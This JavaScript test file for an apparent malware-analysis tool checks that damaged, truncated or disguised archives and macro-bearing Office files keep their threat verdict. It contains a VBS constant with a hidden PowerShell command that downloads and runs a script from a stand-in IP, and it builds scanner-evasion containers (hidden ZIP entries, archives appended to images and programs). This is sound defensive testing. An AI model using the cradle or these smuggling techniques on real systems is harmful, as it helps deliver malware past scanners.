'use strict';
// damaged-files.test.js — a file Loupe fails to read never comes out
// cleaner than one it read, and a damaged or ambiguous container is read
// the way the program that opens it reads it.
//
// Every case goes through the Node build (dist/loupe-mcp.js: detection, the
// analysers, YARA, the contents scan and the verdict) and is built from an
// example fixture: cut short, its central directory zeroed, data put in
// front of it, a second archive or an unlisted entry added. The original's
// verdict must survive, with the damage named; the benign twins (a
// self-extractor, Zip64, a comment with PK in it) must stay low.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const Z = require('../helpers/zip-damage.js');

const REPO = path.resolve(__dirname, '..', '..');
const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');
const EX = path.join(REPO, 'examples');
const read = (rel) => fs.readFileSync(path.join(EX, rel));
const RANK = { low: 1, medium: 2, high: 3, critical: 4 };

let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-damaged-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60000, memoryMb: 512 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

let seq = 0;
async function analyse(bytes, name) {
  const file = path.join(tmp, `${++seq}-${name}`);
  fs.writeFileSync(file, bytes);
  const t0 = Date.now();
  const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots });
  const root = entry.report.root;
  const all = [];
  const walk = (n) => { for (const d of n.detections) all.push(`${d.severity} ${d.category || ''} ${d.text}`); n.children.forEach(walk); };
  walk(root);
  return {
    tier: root.severity, status: root.analysis.status, format: root.format && root.format.id, ms: Date.now() - t0,
    drivers: ((root.verdict && root.verdict.drivers) || []).map(d => `${d.severity} ${d.source} ${d.label}`),
    rows: root.detections.map(d => `${d.severity} ${d.category || ''} ${d.text}`), all, root,
  };
}
const said = (r, re) => r.rows.some(x => re.test(x)) || r.drivers.some(x => re.test(x));

// ── Cut to 60 %: the verdict survives, the damage is named ──────────────────
const CUT = [
  ['office/example.docm', 'critical', /Damaged archive/],
  ['office/xlm-macro.xlsm', 'high', /Damaged archive/],
  ['java/stealer-loader.jar', 'high', /Damaged archive/],
  ['email/example.msg', 'medium', /Analysis incomplete: the Outlook message/],
  ['windows-installers/example.msi', 'medium', /Analysis incomplete: the installer database/],
  ['office/example.doc', 'medium', /Analysis incomplete: the compound-file/],
];
for (const [rel, want, why] of CUT) {
  test(`${rel} cut to 60 %: at least ${want}, and says why`, async () => {
    const src = read(rel);
    const r = await analyse(Z.cut(src, Math.floor(src.length * 0.6)), path.basename(rel));
    assert.ok(RANK[r.tier] >= RANK[want], `${r.tier}: ${r.drivers.join(' | ')}`);
    assert.ok(said(r, why), r.rows.join(' | '));
  });
}

// ── The macro document, damaged every way ───────────────────────────────────
const docm = () => read('office/example.docm');
const DOCM_DAMAGE = {
  'end record removed': () => Z.dropEnd(docm()),
  'central directory zeroed': () => Z.zeroCentral(docm()),
};
for (const [name, make] of Object.entries(DOCM_DAMAGE)) {
  test(`docm, ${name}: still critical by its macro, detected as Word, damage named`, async () => {
    const r = await analyse(make(), 'hash-named-sample');
    assert.equal(r.tier, 'critical', r.drivers.join(' | '));
    assert.equal(r.format, 'docx');
    assert.ok(said(r, /Damaged archive/), r.rows.join(' | '));
  });
}

test('docm with a broken deflate stream in its VBA project: the lost macros are named, not cleared', async () => {
  const r = await analyse(Z.breakDeflate(docm(), 'word/vbaProject.bin'), 'broken-vba.docm');
  assert.ok(RANK[r.tier] >= RANK.medium, r.drivers.join(' | '));
  assert.ok(said(r, /Analysis incomplete: the VBA project/), r.rows.join(' | '));
});

// ── Data in front, archives after archives, hidden entries ──────────────────
test('a JAR behind a shell launcher is analysed as a JAR, whatever its name', async () => {
  const jar = read('java/stealer-loader.jar');
  const r = await analyse(Z.prepend(jar, Buffer.from('#!/bin/sh\nexec java -jar "$0" "$@"\nexit 1\n')), 'update.sh');
  assert.equal(r.format, 'jar');
  assert.equal(r.tier, 'high', r.drivers.join(' | '));
  assert.ok(said(r, /come before the ZIP archive/), r.rows.join(' | '));
});

test('a JAR appended to a program and to a PNG: the program and the image are analysed, and the JAR inside them', async () => {
  const jar = read('java/stealer-loader.jar');
  for (const [head, name] of [[read('pe/tls-callback.exe'), 'tool.exe'], [read('images/example.png'), 'photo.png']]) {
    const r = await analyse(Z.prepend(jar, head), name);
    assert.notEqual(r.format, 'jar', name);
    assert.ok(RANK[r.tier] >= RANK.high, `${name}: ${r.drivers.join(' | ')}`);
    assert.ok(r.drivers.some(d => /ZIP archive at byte/.test(d)), `${name}: ${r.drivers.join(' | ')}`);
  }
});

test('two archives one after another: the macro document 7-Zip shows is analysed too', async () => {
  const first = Z.zip([['invoice.docm', docm(), { store: true }]]);
  const last = Z.zip([['readme.txt', 'Nothing to see here.\n']]);
  const r = await analyse(Buffer.concat([first, last]), 'parcel.zip');
  assert.equal(r.tier, 'critical', r.drivers.join(' | '));
  assert.ok(said(r, /ZIP archives one after another/), r.rows.join(' | '));
});

test('a class the central directory does not list is analysed', async () => {
  const stealer = read('java/stealer-loader.jar');
  const cls = Z.central(stealer).find(x => x.name.endsWith('Collector.class'));
  const zl = require('node:zlib');
  const data = zl.inflateRawSync(stealer.subarray(cls.at + 30 + cls.nameLen + stealer.readUInt16LE(cls.at + 28), cls.at + 30 + cls.nameLen + stealer.readUInt16LE(cls.at + 28) + cls.csize));
  const r = await analyse(Z.hideEntry(read('java/example.jar'), 'com/example/sample/Collector.class', data), 'plugin.jar');
  assert.ok(RANK[r.tier] >= RANK.high, r.drivers.join(' | '));
  assert.ok(said(r, /no central-directory entry/), r.rows.join(' | '));
});

test('a corrupted macro document inside a ZIP inside an email reaches the same verdict', async () => {
  const src = docm();
  const damaged = Z.cut(src, Math.floor(src.length * 0.6));
  const zipped = Z.zip([['INV-2291.docm', damaged]]);
  const b64 = zipped.toString('base64').replace(/.{76}/g, '$&\r\n');
  const eml = ['From: billing@example.invalid', 'To: someone@example.invalid', 'Subject: Invoice', 'Date: Mon, 1 Jan 2024 00:00:00 +0000',
    'MIME-Version: 1.0', 'Content-Type: multipart/mixed; boundary="b"', '', '--b', 'Content-Type: text/plain', '', 'See attached.', '',
    '--b', 'Content-Type: application/zip; name="INV-2291.zip"', 'Content-Transfer-Encoding: base64',
    'Content-Disposition: attachment; filename="INV-2291.zip"', '', b64, '--b--', ''].join('\r\n');
  const r = await analyse(Buffer.from(eml), 'invoice.eml');
  assert.equal(r.tier, 'critical', r.drivers.join(' | '));
  assert.ok(r.all.some(x => /Damaged archive/.test(x)), 'the damage is named where it is');
});

test('a workbook whose content-types part does not inflate is read in bounded time (SheetJS would loop)', async () => {
  // Six bytes of deflate with an invalid block type: SheetJS's own inflater
  // never returns on them.
  const parts = Z.entries(read('office/example.xlsx')).map(([n, d]) =>
    (n === '[Content_Types].xml' ? [n, d, { raw: Buffer.from('9772ec656c73', 'hex') }] : [n, d]));
  const r = await analyse(Z.zip(parts), 'book.xlsx');
  assert.ok(r.ms < 20000, r.ms + ' ms');
  assert.ok(RANK[r.tier] >= RANK.medium);
  assert.ok(said(r, /does not decompress/), r.rows.join(' | '));
});

// ── Benign twins: what ordinary tools write stays low ───────────────────────
test('benign twins: a self-extractor, Zip64, data descriptors, a comment with PK, stray newline', async () => {
  const files = [['readme.txt', 'Release notes.\n'], ['data/values.csv', 'a,b\n1,2\n']];
  const cases = {
    'setup.exe': Z.prepend(Z.zip(files), read('pe/tls-callback.exe'), { absolute: true }),
    'zip64.zip': Z.zip(files, { zip64: true }),
    'stream.zip': Z.zip(files.map(f => [f[0], f[1], { descriptor: true }])),
    'comment.zip': Z.zip(files, { comment: 'Packed by PKZIP. PK PK\u0003' }),
    'newline.zip': Buffer.concat([Z.zip(files), Buffer.from('\n')]),
  };
  const base = (await analyse(read('pe/tls-callback.exe'), 'tool.exe')).tier;
  for (const [name, bytes] of Object.entries(cases)) {
    const r = await analyse(bytes, name);
    // A ZIP behind a program is medium by the YARA rule for any ZIP inside a
    // non-archive (Embedded_ZIP_In_Non_Archive), as before; nothing here
    // raises it further.
    const want = name === 'setup.exe' ? (RANK[base] > RANK.medium ? base : 'medium') : 'low';
    assert.equal(r.tier, want, `${name}: ${r.drivers.join(' | ')}`);
    assert.ok(!r.rows.some(x => /^(medium|high|critical) .*(Damaged|before the ZIP|follow the end|one after another|disagree|central-directory entry)/.test(x)), `${name}: ${r.rows.join(' | ')}`);
  }
});

// ── Principle B for every damaged ZIP-family and compound-file fixture ──────
// Cut short, each is a file Loupe reads only in part: never low.
const STRUCTURED = ['office/example.docx', 'office/example.xlsx', 'office/example.pptx', 'office/example.odt', 'office/example.ods',
  'office/example.odp', 'office/example.xls', 'office/example.ppt', 'java/example.jar', 'java/example.war', 'archives/example.zip',
  'windows-installers/example.msix', 'browser-extensions/benign-firefox.xpi'].filter(rel => fs.existsSync(path.join(EX, rel)));
for (const rel of STRUCTURED) {
  test(`${rel}, cut short: never low, never "nothing found"`, async () => {
    const src = read(rel);
    for (const frac of [0.5, 0.9]) {
      const r = await analyse(Z.cut(src, Math.floor(src.length * frac)), path.basename(rel));
      assert.ok(RANK[r.tier] >= RANK.medium, `${rel} @${frac}: ${r.tier} ${r.drivers.join(' | ')}`);
    }
  });
}

// ── What another reader shows ───────────────────────────────────────────────

const VBS = 'Set s = CreateObject("WScript.Shell")\r\ns.Run "powershell -nop -w hidden -c iex (iwr http://203.0.113.7/a.ps1)"\r\n';

test('an entry only a streaming reader reaches (a deflate stream that ends inside the central size) is analysed', async () => {
  const hidden = Z.forgeLocal({ name: 'evil.vbs', data: read('windows-scripts/example.vbs') }).bytes;
  const front = Z.forgeLocal({ name: 'readme.txt', data: 'Release notes.\n', flags: 8 });
  const b = Z.forge([{ name: 'readme.txt', data: 'Release notes.\n', flags: 8, after: hidden, ccsize: front.body.length + 16 + hidden.length }]);
  const r = await analyse(b, 'notes.zip');
  assert.equal(r.tier, 'critical', r.drivers.join(' | '));
});

test('a ZIP appended to a RAR, a 7-Zip archive, a cabinet, a disk image, a shortcut: readers from the end open it, Loupe analyses it', async () => {
  const z = Z.zip([['invoice.vbs', read('windows-scripts/example.vbs')]]);
  for (const rel of ['archives/example.rar', 'archives/example.7z', 'archives/example.cab', 'archives/example.iso', 'windows-scripts/example.lnk']) {
    const r = await analyse(Buffer.concat([read(rel), z]), 'invoice.zip');
    assert.equal(r.tier, 'critical', `${rel}: ${r.drivers.join(' | ')}`);
    assert.ok(r.drivers.some(d => /ZIP archive at byte/.test(d)), `${rel}: ${r.drivers.join(' | ')}`);
  }
});

test('a binary workbook (.xlsb) is a workbook: detected by its parts, its VBA project read as one, whatever its name', async () => {
  const XLSX = require(path.join(REPO, 'vendor', 'xlsx.full.min.js'));
  const wb = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([['Invoice', 42]]), 'Sheet1');
  const parts = Z.entries(XLSX.write(wb, { bookType: 'xlsb', type: 'buffer' }))
    .concat([['xl/vbaProject.bin', Z.entries(read('office/example.docm')).find(e => e[0] === 'word/vbaProject.bin')[1]]]);
  for (const name of ['book.xlsb', '5d41402abc4b2a76b9719d911017c592']) {
    const r = await analyse(Z.zip(parts), name);
    assert.equal(r.format, 'xlsx', name);
    assert.equal(r.tier, 'critical', `${name}: ${r.drivers.join(' | ')}`);
    assert.ok(r.rows.some(x => /Contains macros|AutoOpen|auto-exec/i.test(x)), `${name}: ${r.rows.join(' | ')}`);
  }
});

// ── Office documents saved as text ──────────────────────────────────────────
// Word opens each of these and runs the macros it carries.

const VBA = () => Z.entries(read('office/example.docm')).find(e => e[0] === 'word/vbaProject.bin')[1];
function activeMime(ole) {
  const zl = require('node:zlib');
  const size = Buffer.alloc(4); size.writeUInt32LE(ole.length);
  const head = Buffer.concat([Buffer.from('ActiveMime\0\0\x01\0\0\0', 'latin1'), Buffer.from([0xf0, 0xff, 0xff, 0xff]), Buffer.alloc(30)]);
  head.writeUInt16LE(0x32 - 46 + 2, 0x1E);
  return Buffer.concat([head.subarray(0, 0x32 - 4), size, zl.deflateSync(ole)]);
}

test('a flat OPC package, Word 2003 XML and an MHT web page with a VBA project: the project is analysed, under any name', async () => {
  const b64 = (b) => b.toString('base64').replace(/.{76}/g, '$&\n');
  const opc = '<?xml version="1.0" standalone="yes"?>\n<?mso-application progid="Word.Document"?>\n'
    + '<pkg:package xmlns:pkg="http://schemas.microsoft.com/office/2006/xmlPackage">'
    + '<pkg:part pkg:name="/word/document.xml" pkg:contentType="application/vnd.ms-word.document.macroEnabled.main+xml"><pkg:xmlData><w:document xmlns:w="x"/></pkg:xmlData></pkg:part>'
    + `<pkg:part pkg:name="/word/vbaProject.bin" pkg:contentType="application/vnd.ms-office.vbaProject"><pkg:binaryData>${b64(VBA())}</pkg:binaryData></pkg:part></pkg:package>\n`;
  const w03 = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<?mso-application progid="Word.Document"?>\n'
    + '<w:wordDocument xmlns:w="http://schemas.microsoft.com/office/word/2003/wordml" w:macrosPresent="yes"><w:docSuppData>'
    + `<w:binData w:name="editdata.mso">${b64(activeMime(VBA()))}</w:binData></w:docSuppData><w:body/></w:wordDocument>\n`;
  const mht = ['MIME-Version: 1.0', 'Content-Type: multipart/related; boundary="----=_NextPart_01"', '', '------=_NextPart_01',
    'Content-Location: file:///C:/doc.htm', 'Content-Type: text/html; charset="utf-8"', '', '<html><body>Invoice</body></html>', '',
    '------=_NextPart_01', 'Content-Location: file:///C:/doc_files/editdata.mso', 'Content-Transfer-Encoding: base64', 'Content-Type: application/x-mso', '',
    activeMime(VBA()).toString('base64').replace(/.{76}/g, '$&\r\n'), '', '------=_NextPart_01--', ''].join('\r\n');
  for (const [text, names] of [[opc, ['invoice.xml', 'invoice.doc']], [w03, ['invoice.xml', 'invoice.doc']], [mht, ['invoice.mht', 'invoice.doc']]]) {
    for (const name of names) {
      const r = await analyse(Buffer.from(text), name);
      assert.ok(RANK[r.tier] >= RANK.high, `${name}: ${r.tier} ${r.drivers.join(' | ')}`);
      assert.ok(r.all.some(x => /Office document saved as one XML file|Word 2003 XML document|single-file web page/.test(x)), `${name}: ${r.rows.join(' | ')}`);
    }
  }
});

test('text under a .doc / .xls name is read for what it is, not as a broken compound file; a pre-97 Word file is a note', async () => {
  const html = await analyse(Buffer.from('<html><body><p>Quarterly figures</p></body></html>\n'), 'report.doc');
  assert.equal(html.format, 'html');
  assert.ok(!html.rows.some(x => /compound-file/.test(x)), html.rows.join(' | '));
  const tsv = await analyse(Buffer.from('name\tamount\nalpha\t1\nbeta\t2\n'), 'export.xls');
  assert.notEqual(tsv.format, 'xls');
  // Word for Windows 2.0: its own header (0xA5DB), not a compound file.
  const w2 = Buffer.concat([Buffer.from([0xDB, 0xA5, 0x2D, 0x00]), Buffer.alloc(1020, 0x20)]);
  const r = await analyse(w2, 'letter.doc');
  assert.equal(r.tier, 'low', r.drivers.join(' | '));
  assert.ok(r.rows.some(x => /before Word 97/.test(x)), r.rows.join(' | '));
});

test('compound-file headers Office reads past (a wrong FAT count, a mini-stream cutoff that is not 4,096) keep the verdict', async () => {
  const src = read('office/ole-objects.ppt');
  for (const [at, value] of [[0x2C, 0], [0x38, 0xFFFFFFFF]]) {
    const b = Buffer.from(src);
    b.writeUInt32LE(value, at);
    const r = await analyse(b, 'deck.ppt');
    assert.equal(r.tier, 'critical', `header 0x${at.toString(16)} = ${value}: ${r.drivers.join(' | ')}`);
  }
  // The root entry gone: the tree of streams cannot be found, and it says so.
  const b = Buffer.from(src);
  const dirAt = 512 + b.readUInt32LE(0x30) * 512;
  b.fill(0, dirAt, dirAt + 128);
  const r = await analyse(b, 'deck.ppt');
  assert.ok(RANK[r.tier] >= RANK.medium && said(r, /root entry is damaged/), `${r.tier}: ${r.drivers.join(' | ')}`);
});

test('a macro part whose local header gives another name: read under the central name Word uses, and the local one', async () => {
  const r = await analyse(Z.renameLocal(docm(), 'word/vbaProject.bin', 'word/vbaProjecx.bin'), 'invoice.docm');
  assert.equal(r.tier, 'critical', r.drivers.join(' | '));
  assert.ok(said(r, /disagree on 1 file name/), r.rows.join(' | '));
});
